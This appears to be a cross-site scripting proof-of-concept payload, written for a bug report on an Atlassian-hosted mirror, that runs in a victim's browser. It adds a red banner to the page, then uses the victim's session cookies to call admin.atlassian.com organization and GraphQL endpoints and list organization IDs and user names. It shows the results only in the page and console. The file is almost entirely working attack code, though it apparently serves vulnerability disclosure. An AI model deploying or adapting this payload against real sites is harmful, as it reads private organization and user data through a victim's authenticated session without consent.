// Harmless PoC for the wac-web atl-paas mirror. Finds the visitor's org by itself, reads its user list into the page only.
(async function(){
  document.title = 'XSS-TRUSTED on ' + location.host;
  var hdr = document.createElement('div');
  hdr.id = 'xss-trusted-banner';
  hdr.style.cssText='position:fixed;z-index:2147483647;top:0;left:0;right:0;background:#c00;color:#fff;font:14px/1.4 monospace;padding:8px 12px;white-space:pre;max-height:60vh;overflow:auto';
  hdr.textContent = 'XSS-TRUSTED executing on ' + location.host + ' (referrer=' + document.referrer + ')';
  document.documentElement.appendChild(hdr);
  function line(s){ hdr.textContent += '\n' + s; console.log('[xss-trusted] ' + s); }
  try {
    var or = await fetch('https://admin.atlassian.com/gateway/api/adminhub/organization/my3?includeUnitAdmins=true', {credentials:'include'});
    var oj = await or.json();
    var orgs = (oj && (oj.data||oj) || []).map(function(o){return (o.id||o.orgId) + ' (' + (o.name || o.displayName) + ')';});
    line('adminhub/organization/my3 status=' + or.status + ' orgs=' + JSON.stringify(orgs));
    for (var i = 0; i < (oj && (oj.data||oj) || []).length; i++) {
      var o = (oj.data||oj)[i];
      var orgId = o.id || o.orgId;
      var q = 'query X($o:String!){admin_users(orgId:$o,first:5){edges{node{name}}}}';
      var r = await fetch('https://admin.atlassian.com/gateway/api/graphql', {method:'POST', credentials:'include', headers:{'content-type':'application/json'}, body: JSON.stringify({query:q, variables:{o:orgId}})});
      var jj = await r.json();
      var users = (jj.data && jj.data.admin_users && jj.data.admin_users.edges || []).map(function(e){return e.node.name;});
      line('org=' + orgId + ' admin_users status=' + r.status + ' users=' + JSON.stringify(users));
    }
  } catch(e) { line('admin read failed: ' + e.message); }
})();
